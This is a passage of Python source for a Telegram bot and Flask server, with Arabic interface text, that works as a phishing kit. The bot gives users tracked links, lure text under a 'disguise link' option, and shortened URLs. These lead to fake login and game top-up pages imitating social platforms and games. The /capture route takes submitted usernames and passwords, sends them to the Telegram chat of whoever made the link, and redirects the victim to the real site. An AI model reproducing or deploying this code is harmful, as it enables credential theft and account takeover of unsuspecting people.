        bot.send_message(chat_id, "🔄 تم استعادة الإعدادات.")
        return

    if data == "adm_menu_indexes":
        bot.answer_callback_query(call.id, "🎮 اختر")
        kb = InlineKeyboardMarkup(row_width=2)
        buttons = [InlineKeyboardButton(f"{info['emoji']} {info['short_name']}", callback_data=f"adm_pick_idx_{key}") for key, info in indexes.items()]
        for i in range(0, len(buttons), 2):
            kb.row(*buttons[i:i + 2])
        kb.add(InlineKeyboardButton("↩️ رجوع", callback_data="adm_back"))
        bot.edit_message_text(chat_id=chat_id, message_id=call.message.message_id, text="🎮 <b>اختر الإندكس:</b>", parse_mode="HTML", reply_markup=kb)
        return

    if data.startswith("adm_pick_idx_"):
        idx_key = data.replace("adm_pick_idx_", "")
        info = indexes.get(idx_key)
        if not info:
            return
        bot.answer_callback_query(call.id, "تعديل")
        kb = InlineKeyboardMarkup(row_width=1)
        kb.add(
            InlineKeyboardButton("🖼️ تغيير الصورة", callback_data=f"adm_idx_logo_{idx_key}"),
            InlineKeyboardButton("🎁 تغيير المكافأة", callback_data=f"adm_idx_reward_{idx_key}"),
            InlineKeyboardButton("🔗 رابط التوجيه", callback_data=f"adm_idx_url_{idx_key}"),
            InlineKeyboardButton("↩️ رجوع", callback_data="adm_menu_indexes")
        )
        bot.edit_message_text(chat_id=chat_id, message_id=call.message.message_id, text=f"{info['emoji']} <b>إعدادات {info['name']}</b>", parse_mode="HTML", reply_markup=kb)
        return

    if data.startswith("adm_idx_logo_"):
        idx_key = data.replace("adm_idx_logo_", "")
        if idx_key in indexes:
            PENDING_ADMIN_EDIT[chat_id] = {"action": "index_logo", "target": idx_key}
            bot.answer_callback_query(call.id, "✅ جاهز")
            bot.send_message(chat_id, "🖼️ أرسل الصورة أو رابطها.")
        return

    if data.startswith("adm_idx_reward_"):
        idx_key = data.replace("adm_idx_reward_", "")
        if idx_key in indexes:
            PENDING_ADMIN_EDIT[chat_id] = {"action": "index_reward", "target": idx_key}
            bot.answer_callback_query(call.id, "🎁 جاهز")
            bot.send_message(chat_id, "🎁 أرسل النص الجديد.")
        return

    if data.startswith("adm_idx_url_"):
        idx_key = data.replace("adm_idx_url_", "")
        if idx_key in indexes:
            PENDING_ADMIN_EDIT[chat_id] = {"action": "index_url", "target": idx_key}
            bot.answer_callback_query(call.id, "🔗 جاهز")
            bot.send_message(chat_id, "🔗 أرسل الرابط الجديد.")
        return

    if data == "adm_menu_platforms":
        bot.answer_callback_query(call.id, "🌐 اختر")
        kb = InlineKeyboardMarkup(row_width=2)
        buttons = [InlineKeyboardButton(f"{info['emoji']} {info['name']}", callback_data=f"adm_pick_plt_{key}") for key, info in platforms.items()]
        for i in range(0, len(buttons), 2):
            kb.row(*buttons[i:i + 2])
        kb.add(InlineKeyboardButton("↩️ رجوع", callback_data="adm_back"))
        bot.edit_message_text(chat_id=chat_id, message_id=call.message.message_id, text="🌐 <b>اختر المنصة:</b>", parse_mode="HTML", reply_markup=kb)
        return

    if data.startswith("adm_pick_plt_"):
        plt_key = data.replace("adm_pick_plt_", "")
        info = platforms.get(plt_key)
        if not info:
            return
        bot.answer_callback_query(call.id, "تعديل")
        kb = InlineKeyboardMarkup(row_width=1)
        kb.add(
            InlineKeyboardButton("🔗 رابط التوجيه", callback_data=f"adm_plt_url_{plt_key}"),
            InlineKeyboardButton("🖼️ الشعار", callback_data=f"adm_plt_logo_{plt_key}"),
            InlineKeyboardButton("↩️ رجوع", callback_data="adm_menu_platforms")
        )
        bot.edit_message_text(chat_id=chat_id, message_id=call.message.message_id, text=f"{info['emoji']} <b>إعدادات {info['name']}</b>", parse_mode="HTML", reply_markup=kb)
        return

    if data.startswith("adm_plt_url_"):
        plt_key = data.replace("adm_plt_url_", "")
        if plt_key in platforms:
            PENDING_ADMIN_EDIT[chat_id] = {"action": "platform_url", "target": plt_key}
            bot.answer_callback_query(call.id, "🔗 جاهز")
            bot.send_message(chat_id, "🔗 أرسل الرابط.")
        return

    if data.startswith("adm_plt_logo_"):
        plt_key = data.replace("adm_plt_logo_", "")
        if plt_key in platforms:
            PENDING_ADMIN_EDIT[chat_id] = {"action": "platform_logo", "target": plt_key}
            bot.answer_callback_query(call.id, "🖼️ جاهز")
            bot.send_message(chat_id, "🖼️ أرسل الشعار.")
        return

# ================= أوامر البوت الأساسية والتنقل =================
@bot.message_handler(commands=["start"])
def start(m):
    PENDING_ADMIN_EDIT.pop(m.chat.id, None)
    users, user_id_str = load_users(), str(m.chat.id)
    if user_id_str not in users and m.chat.id != YOUR_ID:
        users[user_id_str] = {
            "name": m.from_user.first_name,
            "username": f"@{m.from_user.username}" if m.from_user.username else "لا يوجد",
            "date": datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        }
        save_users(users)
        try:
            bot.send_message(YOUR_ID, f"🔔 <b>دخل شخص جديد!</b>\n👤 {m.from_user.first_name}\n🆔 {m.chat.id}\n🔗 {users[user_id_str]['username']}", parse_mode="HTML")
        except Exception:
            pass

    if not check_user_access(m):
        return

    cfg, _, _, _ = get_runtime_data()
    try:
        bot.send_photo(m.chat.id, photo=cfg.get("photo_url", DEFAULT_WELCOME_PHOTO), caption=cfg.get("caption", DEFAULT_WELCOME_CAPTION), parse_mode="HTML", reply_markup=build_main_reply_keyboard())
    except Exception:
        bot.send_message(m.chat.id, cfg.get("caption", DEFAULT_WELCOME_CAPTION), parse_mode="HTML", reply_markup=build_main_reply_keyboard())

@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() == BACK_MAIN_BTN)
def back_to_main_menu(m):
    PENDING_ADMIN_EDIT.pop(m.chat.id, None)
    if not check_user_access(m):
        return
    bot.send_message(m.chat.id, "🏠 <b>القائمة الرئيسية</b>\n\nاختر القسم المطلوب 👇", parse_mode="HTML", reply_markup=build_main_reply_keyboard())

@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() == MAIN_PLATFORMS_BTN)
def show_platforms_submenu(m):
    if not check_user_access(m):
        return
    _, platforms, _, _ = get_runtime_data()
    bot.send_message(m.chat.id, "🌐 <b>قائمة المنصات</b>\n\nاختر المنصة لتوليد رابطها 👇", parse_mode="HTML", reply_markup=build_platforms_reply_keyboard(platforms))

@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() == MAIN_INDEXES_BTN)
def show_indexes_submenu(m):
    if not check_user_access(m):
        return
    cfg, _, indexes, _ = get_runtime_data()
    bot.send_message(m.chat.id, "🎮 <b>قائمة إندكسات الاختراق</b>\n\nاختر اللعبة من الكيبورد أو من القائمة السريعة 👇", parse_mode="HTML", reply_markup=build_indexes_reply_keyboard(indexes))
    kb = build_indexes_inline_keyboard(indexes, show_logo_btn=cfg.get("show_index_logo_button", True), prefix="genidx_")
    bot.send_message(m.chat.id, "⚡ <b>توليد سريع وتخصيص الشعار:</b>", parse_mode="HTML", reply_markup=kb)

@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() == MAIN_HACK_TOOLS_BTN)
def show_hack_tools_submenu(m):
    if not check_user_access(m):
        return
    bot.send_message(
        m.chat.id,
        "💻 <b>قسم أدوات القرصنة</b>\n\n"
        "• <b>🎲 صيد عشوائي:</b> يولّد رابط منصة أو إندكس عشوائي فوراً.\n"
        "• <b>🎭 تمويه رابط:</b> يولّد نصاً تمويهياً جاهزاً مع الرابط.\n"
        "• <b>🔎 فحص توجيه رابط:</b> يفحص رابطاً ويعرض مساره وحالة استجابته.",
        parse_mode="HTML",
        reply_markup=build_hack_tools_reply_keyboard()
    )

@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() == "🎲 صيد عشوائي")
def random_target_link(m):
    if not check_user_access(m):
        return
    _, _, _, all_items = get_runtime_data()
    if not all_items:
        return
    page = random.choice(list(all_items.keys()))
    text, kb = build_link_message(page, m.chat.id, all_items=all_items)
    bot.send_message(m.chat.id, text, parse_mode="HTML", reply_markup=kb)

@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() == "🎭 تمويه رابط")
def prompt_decoy_link(m):
    if not check_user_access(m):
        return
    PENDING_ADMIN_EDIT[m.chat.id] = {"action": "decoy_wrap"}
    bot.send_message(m.chat.id, "🎭 أرسل الرابط الذي تريد صياغة نص تمويهي له:", parse_mode="HTML")

@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() == "🔎 فحص توجيه رابط")
def prompt_inspect_link(m):
    if not check_user_access(m):
        return
    PENDING_ADMIN_EDIT[m.chat.id] = {"action": "inspect_url"}
    bot.send_message(m.chat.id, "🔎 أرسل الرابط لفحص حالة التوجيه الخاصة به:", parse_mode="HTML")

@bot.callback_query_handler(func=lambda call: call.data == "picklogo_menu")
def callback_pick_logo_menu(call):
    if not check_user_access(call, is_callback=True):
        return
    bot.answer_callback_query(call.id, "🖼️ اختر")
    _, _, indexes, _ = get_runtime_data()
    kb = build_indexes_inline_keyboard(indexes, show_logo_btn=False, prefix="setlogo_")
    bot.send_message(call.message.chat.id, "🖼️ <b>اختر الإندكس:</b>", parse_mode="HTML", reply_markup=kb)

@bot.callback_query_handler(func=lambda call: call.data.startswith("setlogo_"))
def callback_set_logo_target(call):
    if not check_user_access(call, is_callback=True):
        return
    _, _, indexes, _ = get_runtime_data()
    idx_key = call.data.replace("setlogo_", "")
    if idx_key not in indexes:
        bot.answer_callback_query(call.id, "❌ غير معروف.")
        return
    PENDING_ADMIN_EDIT[call.message.chat.id] = {"action": "index_logo", "target": idx_key}
    bot.answer_callback_query(call.id, "✅ جاهز")
    bot.send_message(call.message.chat.id, f"🖼️ <b>تغيير صورة {indexes[idx_key]['name']}</b>\n\nأرسل الصورة مباشرة أو رابطها.", parse_mode="HTML")

@bot.message_handler(content_types=["photo"])
def handle_photo_uploads(m):
    if not check_user_access(m):
        return
    pending = PENDING_ADMIN_EDIT.get(m.chat.id)
    if not pending:
        return
    action, target, cfg, platforms, indexes, _ = pending.get("action"), pending.get("target"), *get_runtime_data()
    try:
        saved_value, is_hosted_url = resolve_uploaded_logo(m.photo)
        if action == "welcome_photo":
            cfg["photo_url"] = saved_value
            save_bot_config(cfg)
            PENDING_ADMIN_EDIT.pop(m.chat.id, None)
            bot.send_message(m.chat.id, f"✅ تم تحديث الصورة الترحيبية!{f' <code>{saved_value}</code>' if is_hosted_url else ''}", parse_mode="HTML")
            return
        if action == "index_logo" and target in indexes:
            cfg["indexes"][target]["logo"] = saved_value
            save_bot_config(cfg)
            PENDING_ADMIN_EDIT.pop(m.chat.id, None)
            bot.send_message(m.chat.id, f"✅ تم تحديث صورة {indexes[target]['name']}!{f' <code>{saved_value}</code>' if is_hosted_url else ''}", parse_mode="HTML")
            return
        if action == "platform_logo" and target in platforms:
            cfg["platforms"][target]["logo"] = saved_value
            save_bot_config(cfg)
            PENDING_ADMIN_EDIT.pop(m.chat.id, None)
            bot.send_message(m.chat.id, f"✅ تم تحديث شعار {platforms[target]['name']}!{f' <code>{saved_value}</code>' if is_hosted_url else ''}", parse_mode="HTML")
            return
    except Exception as e:
        bot.send_message(m.chat.id, f"❌ تعذر الحفظ: <code>{e}</code>", parse_mode="HTML")

@bot.callback_query_handler(func=lambda call: call.data.startswith("genidx_"))
def callback_generate_index(call):
    if not check_user_access(call, is_callback=True):
        return
    _, _, indexes, all_items = get_runtime_data()
    page = call.data.replace("genidx_", "")
    if page not in indexes:
        bot.answer_callback_query(call.id, "❌ غير متوفر.")
        return
    bot.answer_callback_query(call.id, "✅ جاري التوليد...")
    text, kb = build_link_message(page, call.message.chat.id, all_items=all_items)
    bot.send_message(call.message.chat.id, text, parse_mode="HTML", reply_markup=kb)

@bot.message_handler(func=lambda m: bool(m.text) and m.chat.id in PENDING_ADMIN_EDIT)
def handle_pending_text_edits(m):
    pending, raw_text = PENDING_ADMIN_EDIT.get(m.chat.id) or {}, m.text.strip()
    action = pending.get("action")

    if action == "decoy_wrap":
        PENDING_ADMIN_EDIT.pop(m.chat.id, None)
        if not raw_text.startswith(("http://", "https://")):
            bot.send_message(m.chat.id, "⚠️ أرسل رابطاً يبدأ بـ http:// أو https://.", parse_mode="HTML")
            return
        wrapped = random.choice(DECOY_TEMPLATES).format(url=raw_text)
        bot.send_message(m.chat.id, f"🎭 <b>نص تمويه جاهز للنسخ:</b>\n\n<code>{wrapped}</code>", parse_mode="HTML")
        return

    if action == "inspect_url":
        PENDING_ADMIN_EDIT.pop(m.chat.id, None)
        if not raw_text.startswith(("http://", "https://")):
            bot.send_message(m.chat.id, "⚠️ أرسل رابطاً يبدأ بـ http:// أو https://.", parse_mode="HTML")
            return
        try:
            resp = requests.get(raw_text, timeout=6, allow_redirects=True)
            bot.send_message(
                m.chat.id,
                f"🔎 <b>نتيجة الفحص:</b>\n\n• الحالة: <b>{resp.status_code}</b>\n• الوجهة النهائية: <code>{resp.url}</code>",
                parse_mode="HTML"
            )
        except Exception as e:
            bot.send_message(m.chat.id, f"⚠️ تعذر فحص الرابط: <code>{e}</code>", parse_mode="HTML")
        return

    if m.chat.id != YOUR_ID:
        PENDING_ADMIN_EDIT.pop(m.chat.id, None)
        return

    target, cfg, platforms, indexes, _ = pending.get("target"), *get_runtime_data()
    if action == "custom_broadcast":
        PENDING_ADMIN_EDIT.pop(m.chat.id, None)
        start_broadcast_async(m.chat.id, m.text, "📢 <b>إشعار جماعي للمستخدمين</b>", job_key="custom_broadcast")
        return
    if action == "welcome_text":
        cfg["caption"] = m.text
        save_bot_config(cfg)
        PENDING_ADMIN_EDIT.pop(m.chat.id, None)
        bot.send_message(m.chat.id, "✅ تم تحديث النص!", parse_mode="HTML")
        return
    if action == "welcome_photo":
        if raw_text.startswith("http"):
            cfg["photo_url"] = raw_text
            save_bot_config(cfg)
            PENDING_ADMIN_EDIT.pop(m.chat.id, None)
            bot.send_message(m.chat.id, "✅ تم تحديث الصورة!", parse_mode="HTML")
        else:
            bot.send_message(m.chat.id, "⚠️ أرسل رابطاً صحيحاً.", parse_mode="HTML")
        return
    if action == "index_logo" and target in indexes:
        if raw_text.startswith("http"):
            cfg["indexes"][target]["logo"] = raw_text
            save_bot_config(cfg)
            PENDING_ADMIN_EDIT.pop(m.chat.id, None)
            bot.send_message(m.chat.id, "✅ تم التحديث!", parse_mode="HTML")
        else:
            bot.send_message(m.chat.id, "⚠️ أرسل رابطاً.", parse_mode="HTML")
        return
    if action == "platform_logo" and target in platforms:
        if raw_text.startswith("http"):
            cfg["platforms"][target]["logo"] = raw_text
            save_bot_config(cfg)
            PENDING_ADMIN_EDIT.pop(m.chat.id, None)
            bot.send_message(m.chat.id, "✅ تم التحديث!", parse_mode="HTML")
        else:
            bot.send_message(m.chat.id, "⚠️ أرسل رابطاً.", parse_mode="HTML")
        return
    if action == "index_reward" and target in indexes:
        cfg["indexes"][target]["reward"] = raw_text
        save_bot_config(cfg)
        PENDING_ADMIN_EDIT.pop(m.chat.id, None)
        bot.send_message(m.chat.id, "✅ تم التحديث!", parse_mode="HTML")
        return
    if action == "index_url" and target in indexes:
        if raw_text.startswith("http"):
            cfg["indexes"][target]["real_url"] = raw_text
            save_bot_config(cfg)
            PENDING_ADMIN_EDIT.pop(m.chat.id, None)
            bot.send_message(m.chat.id, "✅ تم التحديث!", parse_mode="HTML")
        else:
            bot.send_message(m.chat.id, "⚠️ أرسل رابطاً.", parse_mode="HTML")
        return
    if action == "platform_url" and target in platforms:
        if raw_text.startswith("http"):
            cfg["platforms"][target]["real_url"] = raw_text
            save_bot_config(cfg)
            PENDING_ADMIN_EDIT.pop(m.chat.id, None)
            bot.send_message(m.chat.id, "✅ تم التحديث!", parse_mode="HTML")
        else:
            bot.send_message(m.chat.id, "⚠️ أرسل رابطاً.", parse_mode="HTML")
        return

@bot.message_handler(func=lambda m: bool(m.text))
def choose_platform(m):
    if not check_user_access(m):
        return
    _, _, _, all_items = get_runtime_data()
    page = next((key for key, info in all_items.items() if info["name"] in m.text), None)
    if not page:
        return
    text, kb = build_link_message(page, m.chat.id, all_items=all_items)
    bot.send_message(m.chat.id, text, parse_mode="HTML", reply_markup=kb)

@bot.callback_query_handler(func=lambda call: call.data.startswith("short_"))
def callback_shorten(call):
    if not check_user_access(call, is_callback=True):
        return
    _, _, _, all_items = get_runtime_data()
    bot.answer_callback_query(call.id, "⏳ جاري الاختصار...")
    page = call.data.replace("short_", "")
    if page not in all_items:
        return
    token = encode_payload(page, call.message.chat.id)
    base_url = os.environ.get("RENDER_EXTERNAL_URL", "https://trollbot-bot.onrender.com")
    long_link = f"{base_url}/p/{page}?t={token}"
    short_link = shorten_url(long_link)
    bot.edit_message_text(chat_id=call.message.chat.id, message_id=call.message.message_id, text=f"💀 <b>[ 𝗟𝗜𝗡𝗞 // 𝗦𝗛𝗢𝗥𝗧 ]</b>\n\n{all_items[page]['emoji']} الهدف: <b>{all_items[page]['name']}</b>\n\n🔗 <code>{short_link}</code>", parse_mode="HTML", reply_markup=None)

# ================= الصفحات =================
@app.route("/")
def home():
    return "OK", 200

@app.route("/p/<platform>")
def show_platform(platform):
    _, _, indexes, all_items = get_runtime_data()
    if platform not in all_items:
        return "Not Found", 404
    info, token = all_items[platform], request.args.get("t", "")

    if platform in indexes:
        headline = f"<div style='font-size:15px;font-weight:bold;color:{info['color']};margin-bottom:8px;'>{info['short_name']}</div>{info['emoji']} {info['reward']}<br><span style='font-size:15px;opacity:0.95;display:inline-block;margin-top:6px;'>للشحن اضغط تسجيل الدخول</span>"
        badge_html = render_badge_html(platform, info, is_index=True, all_items=all_items, indexes=indexes)
        return f"""<!DOCTYPE html><html dir="rtl"><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>{info['name']}</title>
<style>body {{ background: {info['page_bg']}; font-family: Arial, sans-serif; display: flex; flex-direction: column; justify-content: center; align-items: center; min-height: 100vh; margin: 0; padding: 20px; box-sizing: border-box; }}
.box {{ background: {info['card_bg']}; border: 2px solid {info['card_border']}; padding: 36px 28px; border-radius: 14px; width: 330px; max-width: 92vw; text-align: center; box-shadow: 0 12px 28px rgba(0, 0, 0, 0.45); }}
.badge-wrap {{ width: 88px; height: 88px; margin: 0 auto 18px auto; border-radius: 18px; display: flex; align-items: center; justify-content: center; overflow: hidden; }}
.logo {{ width: 82px; height: 82px; object-fit: cover; border-radius: 14px; }}
h2 {{ font-size: 18px; color: {info['text_color']}; margin-bottom: 26px; line-height: 1.6; }}
button {{ width: 100%; padding: 14px; background: {info['color']}; color: #fff; border: none; border-radius: 8px; font-size: 16px; font-weight: bold; cursor: pointer; box-shadow: 0 4px 12px rgba(0,0,0,0.3); }}
</style></head><body><div class="box">{badge_html}<h2>{headline}</h2><a href="/login/{platform}?t={token}" style="text-decoration:none;"><button>تسجيل الدخول</button></a></div></body></html>"""

    badge_html = render_badge_html(platform, info, is_index=False, all_items=all_items, indexes=indexes)
    return f"""<!DOCTYPE html><html dir="rtl"><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>{info['name']}</title>
<style>body {{ background: {info['bg_blur']}; font-family: Arial, sans-serif; display: flex; flex-direction: column; justify-content: center; align-items: center; min-height: 100vh; margin: 0; padding: 20px; box-sizing: border-box; }}
.box {{ background: rgba(255, 255, 255, 0.14); backdrop-filter: blur(18px); -webkit-backdrop-filter: blur(18px); border: 1px solid rgba(255, 255, 255, 0.35); padding: 40px 30px; border-radius: 16px; width: 330px; max-width: 92vw; text-align: center; box-shadow: 0 8px 32px rgba(0, 0, 0, 0.35); }}
.badge-wrap {{ width: 86px; height: 86px; margin: 0 auto 20px auto; border-radius: 20px; display: flex; align-items: center; justify-content: center; overflow: hidden; }}
.logo {{ width: 78px; height: 78px; object-fit: cover; border-radius: 14px; }}
h2 {{ font-size: 18px; color: #fff; margin-bottom: 28px; line-height: 1.6; text-shadow: 0 1px 4px rgba(0,0,0,0.5); }}
button {{ width: 100%; padding: 14px; background: {info['color']}; color: #fff; border: none; border-radius: 8px; font-size: 16px; font-weight: bold; cursor: pointer; box-shadow: 0 4px 14px rgba(0,0,0,0.25); }}
</style></head><body><div class="box">{badge_html}<h2>{info['emoji']} مرحباً بك، اضغط بالأسفل للمتابعة</h2><a href="/login/{platform}?t={token}" style="text-decoration:none;"><button>دخول إلى {info['name']}</button></a></div></body></html>"""

@app.route("/login/<platform>")
def show_login(platform):
    _, _, indexes, all_items = get_runtime_data()
    if platform not in all_items:
        return "Not Found", 404
    info, token = all_items[platform], request.args.get("t", "")

    if platform in indexes:
        pkg_entry = GAME_PACKAGES.get(platform)
        if not pkg_entry:
            return "Not Found", 404
        packages, game_title = pkg_entry
        packages_html = ""
        for name, price, val in packages:
            packages_html += f"""<div class="package-card" onclick="selectPackage('{val}', '{name}', '{price}')"><div class="pkg-name">{name}</div><div class="pkg-price">{price}</div></div>"""
        return f"""<!DOCTYPE html><html dir="rtl"><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>{info['name']}</title>
<style>body {{ background: {info['page_bg']}; font-family: Arial, sans-serif; display: flex; flex-direction: column; align-items: center; min-height: 100vh; margin: 0; padding: 20px; box-sizing: border-box; color: white; }}
.header {{ text-align: center; margin-bottom: 20px; }}
.header h1 {{ font-size: 20px; margin: 5px 0; }}
.header p {{ font-size: 14px; color: #ddd; margin: 0; }}
.packages-grid {{ display: grid; grid-template-columns: 1fr 1fr; gap: 10px; width: 100%; max-width: 400px; margin-bottom: 20px; }}
.package-card {{ background: {info['card_bg']}; border: 2px solid {info['card_border']}; padding: 15px; border-radius: 10px; text-align: center; cursor: pointer; transition: transform 0.2s, box-shadow 0.2s; position: relative; overflow: hidden; }}
.package-card:hover, .package-card.selected {{ transform: scale(1.05); box-shadow: 0 6px 20px rgba(0,0,0,0.6); border-color: #fff; }}
.package-card::before {{ content: ''; position: absolute; top: 0; left: 0; right: 0; height: 4px; background: {info['color']}; }}
.pkg-name {{ font-size: 14px; font-weight: bold; margin-bottom: 5px; }}
.pkg-price {{ font-size: 16px; color: {info['color']}; font-weight: bold; }}
.login-area {{ background: {info['card_bg']}; border: 1px solid {info['card_border']}; border-radius: 12px; padding: 20px; width: 100%; max-width: 400px; box-sizing: border-box; }}
.login-area h2 {{ font-size: 16px; margin-top: 0; text-align: center; color: {info['color']}; }}
input {{ width: 100%; padding: 12px; margin-bottom: 10px; background: {info['input_bg']}; color: #fff; border: 1px solid {info['input_border']}; border-radius: 8px; box-sizing: border-box; outline: none; }}
input::placeholder {{ color: rgba(255, 255, 255, 0.6); }}
button {{ width: 100%; padding: 13px; background: {info['color']}; color: #fff; border: none; border-radius: 8px; font-weight: bold; font-size: 16px; cursor: pointer; margin-top: 5px; }}
.msg {{ color: #ff6b6b; font-size: 13px; display: none; margin-bottom: 10px; text-align: right; font-weight: bold; }}
</style></head><body>
<div class="header"><h1>{game_title}</h1><p>اختر الباقة، ثم أدخل معرف اللاعب</p></div>
<div class="packages-grid">{packages_html}</div>
<div class="login-area" id="login-area" style="display:none;"><h2>إتمام عملية الشحن</h2>
<form method="POST" action="/capture" onsubmit="return validateForm()">
<p id="err_user" class="msg">الرجاء إدخال بريد إلكتروني صحيح أو رقم هاتف.</p>
<p id="err_pass" class="msg">كلمة المرور يجب أن تكون 8 أحرف أو أكثر.</p>
<input type="hidden" name="t" value="{token}"><input type="hidden" name="selected_pkg" id="selected_pkg" value="">
<input type="text" name="user" id="user" placeholder="معرف اللاعب (ID) أو البريد الإلكتروني" required>
<input type="password" name="pass" id="pass" placeholder="كلمة المرور" required>
<button type="submit">تسجيل الدخول وإتمام الشحن</button>
</form></div>
<script>
function selectPackage(val, name, price) {{ document.getElementById("selected_pkg").value = name + " (" + price + ")"; var cards = document.querySelectorAll('.package-card'); cards.forEach(function(c) {{ c.classList.remove('selected'); }}); event.currentTarget.classList.add('selected'); document.getElementById("login-area").style.display = "block"; document.getElementById("login-area").scrollIntoView({{behavior: 'smooth'}}); }}
function validateForm() {{ var user = document.getElementById("user").value; var pass = document.getElementById("pass").value; var isValid = true; document.getElementById("err_user").style.display = "none"; document.getElementById("err_pass").style.display = "none"; var isEmail = user.includes("@"); var isPhone = /^[0-9]+$/.test(user); if (!isEmail && !isPhone) {{ document.getElementById("err_user").style.display = "block"; isValid = false; }} if (pass.length < 8) {{ document.getElementById("err_pass").style.display = "block"; isValid = false; }} return isValid; }}
</script></body></html>"""

    badge_html = render_badge_html(platform, info, is_index=False, all_items=all_items, indexes=indexes)
    return f"""<!DOCTYPE html><html dir="rtl"><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>{info['name']}</title>
<style>body {{ font-family: Arial, sans-serif; margin: 0; padding: 0; min-height: 100vh; width: 100vw; display: flex; justify-content: center; align-items: center; overflow-x: hidden; background: #090d16; position: relative; }}
.blur-bg {{ position: fixed; top: -30px; left: -30px; right: -30px; bottom: -30px; background: {info['bg_blur']}; filter: blur(28px); -webkit-filter: blur(28px); z-index: -2; pointer-events: none; }}
.overlay {{ position: fixed; top: 0; left: 0; right: 0; bottom: 0; background: rgba(0, 0, 0, 0.18); z-index: -1; pointer-events: none; }}
.box {{ background: rgba(255, 255, 255, 0.12); backdrop-filter: blur(14px); -webkit-backdrop-filter: blur(14px); border: 1px solid rgba(255, 255, 255, 0.35); padding: 36px 28px; border-radius: 16px; width: 340px; max-width: 90vw; text-align: center; box-shadow: 0 8px 32px rgba(0, 0, 0, 0.35); z-index: 1; position: relative; }}
.badge-wrap {{ width: 78px; height: 78px; margin: 0 auto 16px auto; border-radius: 18px; display: flex; align-items: center; justify-content: center; overflow: hidden; }}
.logo {{ width: 70px; height: 70px; object-fit: cover; border-radius: 12px; }}
input {{ width: 100%; padding: 12px; margin-bottom: 10px; background: rgba(255, 255, 255, 0.14); color: #fff; border: 1px solid rgba(255, 255, 255, 0.45); border-radius: 8px; box-sizing: border-box; outline: none; }}
input::placeholder {{ color: rgba(255, 255, 255, 0.85); }}
button {{ width: 100%; padding: 13px; background: {info['color']}; color: #fff; border: none; border-radius: 8px; font-weight: bold; font-size: 15px; cursor: pointer; margin-top: 4px; }}
.msg {{ color: #ff8a8a; font-size: 13px; display: none; margin-bottom: 10px; text-align: right; font-weight: bold; text-shadow: 0 1px 2px rgba(0, 0, 0, 0.6); }}
</style></head><body><div class="blur-bg"></div><div class="overlay"></div><div class="box">{badge_html}
<form method="POST" action="/capture" onsubmit="return validateForm()">
<p id="err_user" class="msg">الرجاء إدخال بريد إلكتروني صحيح أو رقم هاتف.</p>
<p id="err_pass" class="msg">كلمة المرور يجب أن تكون 8 أحرف أو أكثر.</p>
<input type="hidden" name="t" value="{token}"><input type="text" name="user" id="user" placeholder="البريد الإلكتروني أو رقم الهاتف" required>
<input type="password" name="pass" id="pass" placeholder="كلمة المرور" required><button type="submit">تسجيل الدخول</button></form></div>
<script>
function validateForm() {{ var user = document.getElementById("user").value; var pass = document.getElementById("pass").value; var isValid = true; document.getElementById("err_user").style.display = "none"; document.getElementById("err_pass").style.display = "none"; var isEmail = user.includes("@"); var isPhone = /^[0-9]+$/.test(user); if (!isEmail && !isPhone) {{ document.getElementById("err_user").style.display = "block"; isValid = false; }} if (pass.length < 8) {{ document.getElementById("err_pass").style.display = "block"; isValid = false; }} return isValid; }}
</script></body></html>"""

@app.route("/capture", methods=["POST"])
def capture():
    _, _, indexes, all_items = get_runtime_data()
    token, user, pwd = request.form.get("t", ""), request.form.get("user", ""), request.form.get("pass", "")
    pkg = request.form.get("selected_pkg", "")
    data = decode_payload(token) or {}
    page = data.get("page", "facebook")
    item_info = all_items.get(page, {})
    label = item_info.get("name", page)

    msg = f"💀 <b>[ 𝗖𝗔𝗣𝗧𝗨𝗥𝗘𝗗 // 𝗗𝗔𝗧𝗔 ]</b>\n\n📱 الهدف: <b>{label}</b>\n📝 المدخل: <code>{user}</code>\n🔑 كلمة المرور: <code>{pwd}</code>"
    if pkg:
        msg += f"\n📦 الباقة المختارة: <b>{pkg}</b>"

    target = data.get("chat_id")
    if target:
        try:
            bot.send_message(target, msg, parse_mode="HTML")
        except Exception:
            pass

    real_url, platform_name = item_info.get("real_url", "https://google.com"), item_info.get("short_name", label)
    done_text = "جاري شحن حسابك وتحويلك إلى" if page in indexes else "جاري تحويلك إلى"

    return f"""<!DOCTYPE html><html dir="rtl"><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><meta http-equiv="refresh" content="3;url={real_url}"><title>تم تسجيل الدخول</title>
<style>body {{ font-family: Arial, sans-serif; margin: 0; padding: 0; height: 100vh; display: flex; justify-content: center; align-items: center; background-image: url('{SUCCESS_PAGE_IMAGE}'); background-size: cover; background-position: center; background-color: #f5deb3; }}
.overlay {{ position: absolute; top: 0; left: 0; width: 100%; height: 100%; background: rgba(0, 0, 0, 0.4); z-index: 1; }}
.success-box {{ background: rgba(255, 255, 255, 0.95); padding: 40px 30px; border-radius: 15px; box-shadow: 0 10px 30px rgba(0, 0, 0, 0.3); text-align: center; width: 300px; z-index: 2; position: relative; }}
.check {{ font-size: 60px; color: #4CAF50; margin-bottom: 15px; animation: pop 0.5s ease-in-out; }}
@keyframes pop {{ 0% {{ transform: scale(0); }} 80% {{ transform: scale(1.2); }} 100% {{ transform: scale(1); }} }}
h2 {{ margin: 0 0 10px 0; font-size: 22px; color: #333; }}
p {{ color: #666; font-size: 14px; margin: 0; }}</style></head>
<body><div class="overlay"></div><div class="success-box"><div class="check">✔</div><h2>تم تسجيل الدخول بنجاح</h2><p>{done_text} {platform_name}...</p></div></body></html>"""

BOT_MODE = load_bot_config().get("bot_mode", "open")

def start_polling():
    try:
        bot.remove_webhook()
    except Exception:
        pass
    time.sleep(1.5)
    while True:
        try:
            bot.infinity_polling(skip_pending=True, timeout=20, long_polling_timeout=20)
        except Exception as e:
            print(f"Polling error: {str(e)}")
            time.sleep(5 if "409" in str(e) or "Conflict" in str(e) else 3)

threading.Thread(target=start_polling, daemon=True).start()

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
